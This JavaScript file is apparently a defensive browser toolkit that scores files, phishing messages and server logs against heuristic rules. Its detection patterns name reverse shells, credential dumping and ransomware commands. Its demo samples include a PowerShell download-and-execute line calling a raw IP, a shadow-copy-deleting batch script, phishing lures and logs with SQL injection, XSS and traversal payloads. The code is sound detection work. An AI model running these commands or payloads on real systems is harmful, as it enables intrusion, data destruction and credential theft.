(function () {
  // ==================== SHARED HELPERS ====================
  function shannonEntropyBytes(bytes) {
    if (!bytes || bytes.length === 0) return 0;
    const freq = new Uint32Array(256);
    for (let i = 0; i < bytes.length; i++) freq[bytes[i]]++;
    let entropy = 0;
    const len = bytes.length;
    for (let i = 0; i < 256; i++) {
      if (freq[i] === 0) continue;
      const p = freq[i] / len;
      entropy -= p * Math.log2(p);
    }
    return entropy;
  }

  function formatBytes(n) {
    if (!n || n < 1024) return `${n || 0} B`;
    if (n < 1024 * 1024) return `${(n / 1024).toFixed(1)} KB`;
    return `${(n / (1024 * 1024)).toFixed(2)} MB`;
  }

  async function computeSha256(bytes) {
    try {
      if (window.crypto && window.crypto.subtle) {
        const hashBuf = await window.crypto.subtle.digest("SHA-256", bytes);
        return Array.from(new Uint8Array(hashBuf))
          .map(b => b.toString(16).padStart(2, "0"))
          .join("");
      }
    } catch {
      // Fallback for non-secure contexts if needed
    }
    // Lightweight deterministic fallback hash (clearly labeled)
    let h1 = 0xdeadbeef ^ bytes.length;
    let h2 = 0x41c6ce57 ^ bytes.length;
    for (let i = 0; i < bytes.length; i++) {
      const ch = bytes[i];
      h1 = Math.imul(h1 ^ ch, 2654435761);
      h2 = Math.imul(h2 ^ ch, 1597334677);
    }
    const part1 = (h1 >>> 0).toString(16).padStart(8, "0");
    const part2 = (h2 >>> 0).toString(16).padStart(8, "0");
    return `local-fp-${part1}${part2}${(bytes.length >>> 0).toString(16).padStart(8, "0")}`;
  }

  function levenshtein(a, b) {
    const m = a.length;
    const n = b.length;
    const dp = Array.from({ length: m + 1 }, () => new Array(n + 1).fill(0));
    for (let i = 0; i <= m; i++) dp[i][0] = i;
    for (let j = 0; j <= n; j++) dp[0][j] = j;
    for (let i = 1; i <= m; i++) {
      for (let j = 1; j <= n; j++) {
        const cost = a[i - 1] === b[j - 1] ? 0 : 1;
        dp[i][j] = Math.min(dp[i - 1][j] + 1, dp[i][j - 1] + 1, dp[i - 1][j - 1] + cost);
      }
    }
    return dp[m][n];
  }

  // ==================== MALWARE DETECTION ENGINE ====================
  const HIGH_RISK_EXTS = [".exe", ".scr", ".bat", ".cmd", ".ps1", ".vbs", ".vbe", ".js", ".jse", ".hta", ".msi", ".pif", ".dll", ".apk", ".jar", ".lnk"];
  const MACRO_EXTS = [".docm", ".xlsm", ".pptm", ".doc", ".xls", ".ppt"];

  // Note: EICAR string is split so security tools do not flag this JS file itself.
  const EICAR_PART_A = "X5O!P%@AP[4\\PZX54(P^)7CC)7}";
  const EICAR_PART_B = "$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";

  const MALWARE_RULES = [
    {
      id: "CS-MAL-001",
      name: "Encoded PowerShell Execution",
      severity: "critical",
      points: 42,
      regex: /(powershell(\.exe)?\s+.*(-enc|-encodedcommand|-w\s+hidden|-nop|bypass|iex\s*\(|downloadstring))/i,
      desc: "Common fileless malware loader using obfuscated/hidden PowerShell commands."
    },
    {
      id: "CS-MAL-002",
      name: "Process Injection API Pattern",
      severity: "critical",
      points: 38,
      regex: /(VirtualAlloc(Ex)?|WriteProcessMemory|CreateRemoteThread|NtUnmapViewOfSection|QueueUserAPC)/i,
      desc: "Windows memory APIs often abused to inject malicious shellcode into running processes."
    },
    {
      id: "CS-MAL-003",
      name: "Ransomware Behavior Indicators",
      severity: "critical",
      points: 45,
      regex: /(vssadmin\s+delete\s+shadows|wbadmin\s+delete|bcdedit.*recoveryenabled\s+no|your files (have been|are) encrypted|bitcoin|monero|decrypt.*key)/i,
      desc: "Matches shadow-copy deletion or ransom note phrasing typical of ransomware."
    },
    {
      id: "CS-MAL-004",
      name: "Reverse Shell / Backdoor Snippet",
      severity: "critical",
      points: 44,
      regex: /(\/bin\/(ba)?sh\s+-i|nc\s+-e\s+\/bin|bash\s+-i\s+>&\s+\/dev\/tcp|socket\.socket\(.*connect|pty\.spawn)/i,
      desc: "Pattern matches an interactive reverse shell connecting back to an attacker host."
    },
    {
      id: "CS-MAL-005",
      name: "Credential Dumping Reference",
      severity: "high",
      points: 34,
      regex: /(mimikatz|sekurlsa|lsass\.exe|procdump.*lsass|sam\s+dump|keylogger|GetAsyncKeyState)/i,
      desc: "References known credential theft or keystroke capture techniques."
    },
    {
      id: "CS-MAL-006",
      name: "Suspicious Dropper / Script Execution",
      severity: "high",
      points: 26,
      regex: /(WScript\.Shell|ADODB\.Stream|certutil\s+-urlcache|bitsadmin\s+\/transfer|mshta\s+http|regsvr32\s+\/s\s+\/n\s+\/u|eval\s*\(\s*atob\s*\()/i,
      desc: "Living-off-the-land binary (LOLBin) or script obfuscation frequently used by droppers."
    },
    {
      id: "CS-MAL-007",
      name: "Suspicious Persistence Mechanism",
      severity: "medium",
      points: 20,
      regex: /(CurrentVersion\\Run|schtasks\s+\/create|crontab\s+-e|systemctl\s+enable|HKCU\\Software\\Microsoft\\Windows)/i,
      desc: "Attempts to survive reboots via registry Run keys, scheduled tasks, or startup jobs."
    },
    {
      id: "CS-MAL-008",
      name: "Embedded Remote URL / Raw IP",
      severity: "low",
      points: 10,
      regex: /https?:\/\/(?:\d{1,3}\.){3}\d{1,3}(?::\d+)?\//i,
      desc: "Connects directly to an IPv4 address over HTTP/HTTPS instead of a named domain."
    }
  ];

  function detectFileMagic(bytes) {
    if (!bytes || bytes.length < 4) return "Plain / Unknown";
    if (bytes[0] === 0x4d && bytes[1] === 0x5a) return "Windows Executable (PE / MZ)";
    if (bytes[0] === 0x7f && bytes[1] === 0x45 && bytes[2] === 0x4c && bytes[3] === 0x46) return "Linux Binary (ELF)";
    if (bytes[0] === 0x25 && bytes[1] === 0x50 && bytes[2] === 0x44 && bytes[3] === 0x46) return "PDF Document";
    if (bytes[0] === 0x50 && bytes[1] === 0x4b && bytes[2] === 0x03 && bytes[3] === 0x04) return "ZIP / Office OpenXML Archive";
    if (bytes[0] === 0xca && bytes[1] === 0xfe && bytes[2] === 0xba && bytes[3] === 0xbe) return "macOS Mach-O / Java Class";
    if (bytes[0] === 0x89 && bytes[1] === 0x50 && bytes[2] === 0x4e && bytes[3] === 0x47) return "PNG Image";
    if (bytes[0] === 0xff && bytes[1] === 0xd8 && bytes[2] === 0xff) return "JPEG Image";
    return "Text / Script / Generic Data";
  }

  async function scanMalwareInput({ name = "pasted-sample.txt", bytes, textContent }) {
    const rawBytes = bytes || new TextEncoder().encode(textContent || "");
    const decodedText = textContent !== undefined
      ? textContent
      : new TextDecoder("utf-8", { fatal: false }).decode(rawBytes.slice(0, 200000));

    const sha256 = await computeSha256(rawBytes);
    const entropy = shannonEntropyBytes(rawBytes);
    const magic = detectFileMagic(rawBytes);
    const lowerName = (name || "").toLowerCase();

    let score = 0;
    const findings = [];

    // Safe EICAR AV test signature check
    const eicarFull = EICAR_PART_A + EICAR_PART_B;
    if (decodedText.includes(eicarFull)) {
      score += 98;
      findings.push({
        id: "CS-MAL-EICAR",
        name: "EICAR Standard Antivirus Test Signature",
        severity: "critical",
        points: 98,
        desc: "Safe industry-standard test file triggered detection as expected (not real malware)."
      });
    }

    // Double extension trick (e.g. invoice.pdf.exe)
    if (/\.(pdf|doc|docx|xls|xlsx|jpg|png|txt|zip)\.(exe|scr|bat|cmd|ps1|vbs|js|hta)$/i.test(lowerName)) {
      score += 36;
      findings.push({
        id: "CS-MAL-EXT",
        name: "Disguised Double File Extension",
        severity: "high",
        points: 36,
        desc: `File name "${name}" hides an executable extension behind a normal document extension.`
      });
    } else if (HIGH_RISK_EXTS.some(ext => lowerName.endsWith(ext))) {
      score += 18;
      findings.push({
        id: "CS-MAL-TYPE",
        name: "Executable / Script File Type",
        severity: "medium",
        points: 18,
        desc: `File "${name}" uses an extension capable of running code directly on the device.`
      });
    } else if (MACRO_EXTS.some(ext => lowerName.endsWith(ext))) {
      score += 12;
      findings.push({
        id: "CS-MAL-MACRO",
        name: "Macro-Capable Office Document",
        severity: "medium",
        points: 12,
        desc: "Legacy/macro-enabled Office documents can contain automated VBA scripts."
      });
    }

    // Magic bytes vs extension mismatch (e.g., PE executable disguised as .pdf/.jpg)
    if (magic.startsWith("Windows Executable") && /\.(pdf|jpg|jpeg|png|txt|doc|docx|xlsx)$/i.test(lowerName)) {
      score += 45;
      findings.push({
        id: "CS-MAL-SPOOF",
        name: "Spoofed File Header (MZ Executable Disguise)",
        severity: "critical",
        points: 45,
        desc: `Header bytes reveal a Windows PE executable even though the name ends in "${name.split(".").pop()}".`
      });
    }

    // PDF active JavaScript / auto-launch
    if (magic === "PDF Document" && /\/(JavaScript|JS|OpenAction|Launch|EmbeddedFile)\b/i.test(decodedText)) {
      score += 28;
      findings.push({
        id: "CS-MAL-PDF",
        name: "PDF Contains Active Scripts / Auto-Action",
        severity: "high",
        points: 28,
        desc: "Suspicious PDF tags (/JS, /OpenAction, or /Launch) can trigger malicious code on open."
      });
    }

    // High entropy check (packed/encrypted payload)
    const isMediaOrZip = magic.includes("PNG") || magic.includes("JPEG") || magic.includes("ZIP");
    if (entropy >= 7.2 && rawBytes.length > 512 && !isMediaOrZip) {
      score += 24;
      findings.push({
        id: "CS-MAL-ENT",
        name: "High Shannon Entropy (Packed / Encrypted)",
        severity: "high",
        points: 24,
        desc: `Entropy is ${entropy.toFixed(2)} / 8.00 bits/byte, typical of packed or encrypted malware payloads.`
      });
    }

    // Pattern / YARA-style rule checks
    for (const rule of MALWARE_RULES) {
      if (rule.regex.test(decodedText)) {
        score += rule.points;
        findings.push(rule);
      }
    }

    score = Math.min(100, Math.round(score));
    let verdict = "Clean";
    let severity = "low";
    let advice = "No known malware indicators were matched. Still only open files from sources you trust.";

    if (score >= 70) {
      verdict = "Malicious";
      severity = "critical";
      advice = "DO NOT OPEN OR EXECUTE this file. Quarantine immediately, delete safely, and run a full endpoint scan.";
    } else if (score >= 30) {
      verdict = "Suspicious";
      severity = "high";
      advice = "Treat with caution. Do not run macros or scripts. Verify with the sender through a separate channel.";
    } else if (score >= 12) {
      verdict = "Low Risk";
      severity = "medium";
      advice = "Minor risk signals detected (such as an executable file type). Confirm source authenticity before opening.";
    }

    return {
      name,
      size: rawBytes.length,
      sizeFormatted: formatBytes(rawBytes.length),
      magic,
      sha256,
      entropy: Number(entropy.toFixed(2)),
      score,
      verdict,
      severity,
      advice,
      findings,
      timestamp: Date.now()
    };
  }

  const MALWARE_SAMPLES = {
    eicar: {
      name: "eicar_safe_test.txt",
      text: EICAR_PART_A + EICAR_PART_B
    },
    powershell: {
      name: "invoice_2026.pdf.ps1",
      text: "powershell.exe -NoP -W Hidden -ExecutionPolicy Bypass -EncodedCommand SQBFAFgA\nInvoke-Expression (New-Object Net.WebClient).DownloadString('http://185.220.101.44:8080/stage2.ps1')\nschtasks /create /tn WindowsUpdate /tr cmd.exe"
    },
    ransom: {
      name: "urgent_payment_notice.bat",
      text: "@echo off\nvssadmin delete shadows /all /quiet\nbcdedit /set {default} recoveryenabled no\necho Your files have been encrypted. Send bitcoin to decrypt key."
    },
    clean: {
      name: "meeting-notes.txt",
      text: "Team Sync Notes - Q4\n- Review network firewall policy updates\n- Schedule beginner cybersecurity training session\n- Update TLS certificates before renewal deadline."
    }
  };

  // ==================== PHISHING DETECTION ENGINE ====================
  const TRUSTED_BRANDS = [
    "google", "microsoft", "apple", "amazon", "paypal", "netflix",
    "facebook", "instagram", "linkedin", "github", "dropbox", "chase",
    "bankofamerica", "wellsfargo", "citibank", "binance", "coinbase", "whatsapp"
  ];

  const SUSPICIOUS_TLDS = [".zip", ".xyz", ".top", ".click", ".tk", ".ml", ".ga", ".cf", ".gq", ".buzz", ".work", ".rest", ".support", ".cam"];
  const SHORTENERS = ["bit.ly", "tinyurl.com", "t.co", "goo.gl", "rb.gy", "is.gd", "ow.ly", "shorturl.at"];
  const PHISH_URL_WORDS = ["login", "signin", "verify", "secure", "account", "update", "confirm", "password", "billing", "wallet", "suspend", "unlock", "webscr", "otp"];
  const PHISH_TEXT_PATTERNS = [
    { name: "Urgent / Threatening Language", points: 24, severity: "high", regex: /(urgent|immediately|within\s+\d+\s*hours?|account\s+(has\s+been\s+)?suspended|permanently\s+closed|final\s+notice|act\s+now|locked\s+out)/i, desc: "Creates panic so victims click without double-checking." },
    { name: "Credential / OTP Request", points: 32, severity: "critical", regex: /(verify\s+your\s+(password|account|identity|pin)|enter\s+your\s+(otp|cvv|card|seed\s+phrase|ssn)|confirm\s+your\s+credentials|login\s+below)/i, desc: "Real banks and tech companies never ask for passwords, OTPs, or CVVs via email/SMS." },
    { name: "Too-Good-To-Be-True Prize / Money", points: 26, severity: "high", regex: /(congratulations.*won|claim\s+your\s+(prize|reward|refund|gift)|free\s+iphone|lottery\s+winner|unclaimed\s+funds|double\s+your\s+crypto)/i, desc: "Uses fake rewards or refunds to lure clicks." },
    { name: "Financial / Wire Pressure", points: 22, severity: "medium", regex: /(wire\s+transfer|gift\s+cards?|crypto\s+wallet|overdue\s+invoice|tax\s+penalty|irs\s+action)/i, desc: "Pressures victim into an irreversible payment method." },
    { name: "Generic Greeting", points: 10, severity: "low", regex: /(dear\s+(customer|user|valued\s+member|account\s+holder|sir\/madam))/i, desc: "Legitimate services usually address you by your real name." }
  ];

  function analyzeUrl(rawUrl) {
    let urlStr = (rawUrl || "").trim();
    if (!urlStr) return null;
    const normalized = /^https?:\/\//i.test(urlStr) ? urlStr : `http://${urlStr}`;
    let parsed;
    try {
      parsed = new URL(normalized);
    } catch {
      return {
        url: urlStr,
        host: urlStr,
        score: 40,
        verdict: "Suspicious",
        severity: "medium",
        flags: [{ name: "Malformed URL Format", severity: "medium", points: 40, desc: "URL could not be parsed cleanly and may use obfuscation tricks." }]
      };
    }

    const host = parsed.hostname.toLowerCase();
    const fullLower = parsed.href.toLowerCase();
    const flags = [];
    let score = 0;

    if (parsed.protocol === "http:") {
      score += 14;
      flags.push({ name: "Unencrypted HTTP Connection", severity: "low", points: 14, desc: "Site does not use HTTPS encryption; sensitive data could be intercepted." });
    }

    if (/^(?:\d{1,3}\.){3}\d{1,3}$/.test(host)) {
      score += 36;
      flags.push({ name: "Raw IP Address Hostname", severity: "critical", points: 36, desc: `Uses IP "${host}" instead of a real company domain name.` });
    }

    if (parsed.username || urlStr.includes("@")) {
      score += 35;
      flags.push({ name: "@ Symbol Redirect Trick", severity: "critical", points: 35, desc: "Browsers ignore text before '@' and open the domain after it to fool users." });
    }

    if (host.includes("xn--")) {
      score += 32;
      flags.push({ name: "Punycode Homograph Domain", severity: "high", points: 32, desc: "Uses lookalike international characters (xn--) to impersonate a known site." });
    }

    if (SUSPICIOUS_TLDS.some(tld => host.endsWith(tld))) {
      score += 22;
      flags.push({ name: "High-Abuse Top-Level Domain", severity: "medium", points: 22, desc: `Domain ends in a TLD commonly abused in phishing campaigns (${host.split(".").pop()}).` });
    }

    if (SHORTENERS.includes(host)) {
      score += 20;
      flags.push({ name: "URL Shortener Hides Destination", severity: "medium", points: 20, desc: "Short links conceal the true target website." });
    }

    const parts = host.split(".");
    if (parts.length >= 4) {
      score += 18;
      flags.push({ name: "Excessive Subdomains", severity: "medium", points: 18, desc: `Domain has ${parts.length} levels ("${host}"), often used to hide the real root domain.` });
    }

    // Lookalike / Brand Spoofing check
    const domainCore = parts.length >= 2 ? parts[parts.length - 2] : host;
    for (const brand of TRUSTED_BRANDS) {
      // Brand appears in subdomain/path or hyphenated combo, not actual root domain
      if (domainCore !== brand && host.includes(brand)) {
        score += 38;
        flags.push({
          name: `Possible "${brand.toUpperCase()}" Impersonation`,
          severity: "critical",
          points: 38,
          desc: `Contains "${brand}" outside the true official domain (actual root domain: "${domainCore}.${parts[parts.length - 1] || ""}").`
        });
        break;
      }
      // Typosquatting distance check (e.g., paypa1, g00gle, microsofl)
      const normalizedCore = domainCore.replace(/0/g, "o").replace(/1/g, "l").replace(/3/g, "e").replace(/5/g, "s");
      if (domainCore !== brand && (normalizedCore === brand || (brand.length >= 6 && levenshtein(normalizedCore, brand) === 1))) {
        score += 42;
        flags.push({
          name: `Typosquatting Lookalike of "${brand}"`,
          severity: "critical",
          points: 42,
          desc: `"${domainCore}" closely mimics "${brand}" using swapped letters or digits.`
        });
        break;
      }
    }

    // Phishing keywords in URL path/host
    const matchedWords = PHISH_URL_WORDS.filter(w => fullLower.includes(w));
    if (matchedWords.length >= 2) {
      score += 18;
      flags.push({ name: "Deceptive Credential Keywords", severity: "medium", points: 18, desc: `URL contains multiple sensitive keywords: ${matchedWords.slice(0, 4).join(", ")}.` });
    } else if (matchedWords.length === 1 && score > 0) {
      score += 8;
      flags.push({ name: "Sensitive Path Keyword", severity: "low", points: 8, desc: `Contains "${matchedWords[0]}" alongside other risk indicators.` });
    }

    if (urlStr.length > 85) {
      score += 10;
      flags.push({ name: "Unusually Long URL", severity: "low", points: 10, desc: "Long URLs are often used to obscure the real hostname on small screens." });
    }

    score = Math.min(100, score);
    let verdict = "Safe";
    let severity = "low";
    if (score >= 60) {
      verdict = "Phishing";
      severity = "critical";
    } else if (score >= 25) {
      verdict = "Suspicious";
      severity = "high";
    }

    return {
      url: parsed.href,
      host,
      protocol: parsed.protocol.replace(":", "").toUpperCase(),
      score,
      verdict,
      severity,
      flags
    };
  }

  function analyzePhishing({ url = "", sender = "", message = "" }) {
    const findings = [];
    let score = 0;

    const urlsFound = [];
    if (url.trim()) urlsFound.push(url.trim());
    const textUrls = (message || "").match(/https?:\/\/[^\s<>")']+/gi) || [];
    textUrls.forEach(u => {
      if (!urlsFound.includes(u)) urlsFound.push(u);
    });

    const urlReports = urlsFound.map(analyzeUrl).filter(Boolean);
    urlReports.forEach(r => {
      score = Math.max(score, r.score);
      r.flags.forEach(f => findings.push({ ...f, source: r.host }));
    });

    // Sender checks
    if (sender.trim()) {
      const s = sender.trim().toLowerCase();
      const freeProviders = ["gmail.com", "yahoo.com", "hotmail.com", "outlook.com"];
      const mentionsBrand = TRUSTED_BRANDS.some(b => s.includes(b));
      const usesFree = freeProviders.some(p => s.endsWith("@" + p) || s.includes("@" + p));
      if (mentionsBrand && usesFree) {
        score += 30;
        findings.push({
          name: "Spoofed Brand Using Free Email",
          severity: "high",
          points: 30,
          source: sender.trim(),
          desc: "Official banks and major brands do not send security alerts from @gmail.com / @yahoo.com."
        });
      }
      if (SUSPICIOUS_TLDS.some(tld => s.endsWith(tld))) {
        score += 20;
        findings.push({
          name: "Sender Uses High-Risk Domain",
          severity: "medium",
          points: 20,
          source: sender.trim(),
          desc: "Sender domain uses a TLD frequently associated with spoofed emails."
        });
      }
    }

    // Message body checks
    if (message.trim()) {
      PHISH_TEXT_PATTERNS.forEach(pat => {
        if (pat.regex.test(message)) {
          score += pat.points;
          findings.push({
            name: pat.name,
            severity: pat.severity,
            points: pat.points,
            source: "Message Text",
            desc: pat.desc
          });
        }
      });
    }

    score = Math.min(100, Math.round(score));
    let verdict = "Likely Safe";
    let severity = "low";
    let advice = "No strong phishing signals were found. Still verify unexpected links or attachments before clicking.";

    if (score >= 60) {
      verdict = "Phishing Detected";
      severity = "critical";
      advice = "DO NOT click links, reply, or share passwords/OTPs. Delete or report the message immediately.";
    } else if (score >= 28) {
      verdict = "Suspicious";
      severity = "high";
      advice = "Verify directly by typing the official website address into Chrome yourself instead of clicking the link.";
    }

    return {
      score,
      verdict,
      severity,
      advice,
      urlReports,
      findings,
      timestamp: Date.now()
    };
  }

  const PHISHING_SAMPLES = {
    fake_bank: {
      url: "http://paypa1-secure-verify.login-support.xyz/account/update?confirm=1",
      sender: "security-paypal-alerts@gmail.com",
      message: "Dear Customer, URGENT! Your account has been suspended within 24 hours. Verify your password and enter your OTP immediately using the link above to avoid permanent closure."
    },
    fake_prize: {
      url: "https://bit.ly/claim-free-reward-2026",
      sender: "rewards@amazon-winner-team.top",
      message: "Congratulations! You have won a free iPhone. Claim your prize now by confirming your credentials and paying a small gift card fee."
    },
    safe_site: {
      url: "https://github.com/explore",
      sender: "noreply@github.com",
      message: "Hi Alex, here is your weekly summary of open-source repositories you follow. No action is required."
    }
  };

  // ==================== CYBER ATTACK LOG SCANNER ====================
  const ATTACK_SIGNATURES = [
    { id: "ATT-SQLI", mitre: "T1190", name: "SQL Injection (SQLi)", severity: "critical", regex: /(union\s+select|or\s+1\s*=\s*1|'--|information_schema|sleep\(\d+\)|benchmark\()/i, fix: "Use parameterized SQL queries and block attacker IP at your WAF." },
    { id: "ATT-XSS", mitre: "T1059.007", name: "Cross-Site Scripting (XSS)", severity: "high", regex: /(<script|javascript:|onerror\s*=|onload\s*=|document\.cookie)/i, fix: "Escape untrusted HTML output and deploy a strict Content-Security-Policy header." },
    { id: "ATT-CMD", mitre: "T1059", name: "OS Command Injection", severity: "critical", regex: /(;\s*(cat|ls|whoami|id|wget|curl|nc|bash)\b|\|\|\s*whoami|`whoami`|\$\(curl)/i, fix: "Never pass raw user input to shell commands; validate strict allow-lists." },
    { id: "ATT-LFI", mitre: "T1083", name: "Path Traversal / LFI", severity: "high", regex: /(\.\.\/|\.\.\\|\/etc\/passwd|\/etc\/shadow|boot\.ini|win\.ini)/i, fix: "Normalize file paths and restrict web file access to an approved root directory." },
    { id: "ATT-SSH", mitre: "T1110", name: "Brute-Force Authentication", severity: "high", regex: /(failed password|invalid user|authentication failure|brute.?force|401 unauthorized.*repeated)/i, fix: "Enable MFA, switch to SSH keys, and configure fail2ban / IP rate-limiting." },
    { id: "ATT-DDOS", mitre: "T1498", name: "DDoS / Flood Traffic", severity: "critical", regex: /(syn\s*flood|udp\s*flood|http\s*flood|ddos|rate\s+limit\s+exceeded)/i, fix: "Turn on SYN cookies, rate-limiting, and CDN/upstream DDoS scrubbing." },
    { id: "ATT-SCAN", mitre: "T1046", name: "Network Port Scan / Recon", severity: "medium", regex: /(nmap|masscan|zmap|nikto|port\s*scan|sqlmap)/i, fix: "Drop unsolicited scan traffic and hide unnecessary open ports behind a firewall." },
    { id: "ATT-C2", mitre: "T1071", name: "Malware C2 / Exfiltration", severity: "critical", regex: /(beacon|c2-relay|exfil|dns\s*tunnel|meterpreter|cobalt\s*strike)/i, fix: "Isolate the internal host immediately and reset compromised credentials." }
  ];

  function scanSecurityLogs(rawText) {
    const lines = (rawText || "").split(/\r?\n/).map(l => l.trim()).filter(Boolean);
    const detections = [];
    const severityCounts = { critical: 0, high: 0, medium: 0, low: 0 };

    lines.forEach((line, idx) => {
      const ips = line.match(/\b(?:\d{1,3}\.){3}\d{1,3}\b/g) || [];
      for (const sig of ATTACK_SIGNATURES) {
        if (sig.regex.test(line)) {
          severityCounts[sig.severity]++;
          detections.push({
            lineNumber: idx + 1,
            id: sig.id,
            mitre: sig.mitre,
            name: sig.name,
            severity: sig.severity,
            ip: ips[0] || "Unknown IP",
            evidence: line.slice(0, 160),
            fix: sig.fix
          });
        }
      }
    });

    const riskScore = Math.min(100, severityCounts.critical * 30 + severityCounts.high * 18 + severityCounts.medium * 10);
    return {
      linesScanned: lines.length,
      detections,
      severityCounts,
      riskScore
    };
  }

  const SAMPLE_LOGS = [
    '2026-12-19 19:40:12 GET /login?user=admin\' OR 1=1-- HTTP/1.1 src=185.220.101.44',
    '2026-12-19 19:40:15 sshd[2412]: Failed password for root from 91.214.124.88 port 53210 ssh2',
    '2026-12-19 19:40:19 GET /download?file=../../../../etc/passwd HTTP/1.1 src=45.155.205.233',
    '2026-12-19 19:40:22 IDS Alert: masscan port scan detected from 194.26.135.72',
    '2026-12-19 19:40:25 POST /search body=<script>alert(document.cookie)</script> src=103.149.28.19',
    '2026-12-19 19:40:29 GET /ping?host=8.8.8.8;cat /etc/shadow HTTP/1.1 src=91.214.124.88',
    '2026-12-19 19:40:33 FW DROP SYN flood burst targeting 10.0.1.24:443 src=45.155.205.233',
    '2026-12-19 19:40:38 GET /api/v2/health HTTP/2 200 OK src=10.0.1.12'
  ].join("\n");

  window.CYBERSHEILD_SCANNERS = {
    scanMalwareInput,
    MALWARE_SAMPLES,
    analyzePhishing,
    analyzeUrl,
    PHISHING_SAMPLES,
    scanSecurityLogs,
    SAMPLE_LOGS,
    formatBytes
  };
})();
